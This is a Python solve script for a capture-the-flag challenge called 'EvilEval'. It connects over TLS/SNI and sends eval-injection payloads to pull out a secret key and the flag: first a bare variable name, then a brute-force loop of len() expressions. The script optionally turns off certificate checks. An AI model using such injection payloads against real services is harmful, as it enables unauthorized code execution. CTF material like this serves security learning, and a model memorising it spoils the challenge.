#!/usr/bin/env python3
import argparse
import socket
import ssl
import time


def recv_some(sock, timeout=2.0):
    sock.settimeout(timeout)
    chunks = []
    start = time.time()

    while time.time() - start < timeout:
        try:
            data = sock.recv(4096)
            if not data:
                break
            chunks.append(data)

            text = b"".join(chunks)
            if b"> Enter your input:" in text:
                break
            if b"MetaCTF{" in text or b"CTF{" in text or b"flag{" in text:
                break

        except socket.timeout:
            break

    return b"".join(chunks)


def connect_tls(host, port, insecure=False):
    raw = socket.create_connection((host, port), timeout=10)

    if insecure:
        ctx = ssl._create_unverified_context()
    else:
        ctx = ssl.create_default_context()

    # server_hostname=host rất quan trọng vì server dùng SNI routing
    return ctx.wrap_socket(raw, server_hostname=host)


def try_payload(host, port, payload, insecure=False, verbose=False):
    s = connect_tls(host, port, insecure=insecure)

    try:
        banner = recv_some(s, timeout=5.0)
        if verbose:
            print("[<] banner:")
            print(banner.decode(errors="ignore"))

        if verbose:
            print(f"[>] payload: {payload!r}")

        s.sendall(payload.encode() + b"\n")

        out = recv_some(s, timeout=5.0)
        text = out.decode(errors="ignore")

        if verbose:
            print("[<] response:")
            print(text)

        return text

    finally:
        s.close()


def main():
    parser = argparse.ArgumentParser(
        description="Solve EvilEval with TLS/SNI connection"
    )
    parser.add_argument("host", help="challenge host")
    parser.add_argument("port", type=int, help="challenge port")
    parser.add_argument(
        "--insecure",
        action="store_true",
        help="disable TLS certificate verification",
    )
    parser.add_argument(
        "-v",
        "--verbose",
        action="store_true",
        help="print banner and raw response",
    )
    args = parser.parse_args()

    print(f"[*] Connecting to {args.host}:{args.port} with TLS/SNI")

    # Main intended solve: eval('key') reads global variable key
    text = try_payload(
        args.host,
        args.port,
        "key",
        insecure=args.insecure,
        verbose=args.verbose,
    )

    print(text)

    if "MetaCTF{" in text or "CTF{" in text or "flag{" in text:
        print("[+] Solved with payload: key")
        return

    print("[!] Payload 'key' did not immediately return flag.")
    print("[*] Trying fallback brute force with len('aaaa...') payloads")

    # Fallback nếu server đổi không cho đọc biến key.
    # key nằm trong 0..254 vì app.py có: key = ... % 255
    for n in range(255):
        payload = 'len("' + ("a" * n) + '")'

        try:
            text = try_payload(
                args.host,
                args.port,
                payload,
                insecure=args.insecure,
                verbose=False,
            )
        except Exception as e:
            print(f"[!] Error at n={n}: {e}")
            continue

        if "MetaCTF{" in text or "CTF{" in text or "flag{" in text:
            print(f"[+] Solved with fallback n={n}")
            print(f"[+] payload = {payload}")
            print(text)
            return

    print("[-] Failed. Try running with -v or --insecure.")


if __name__ == "__main__":
    main()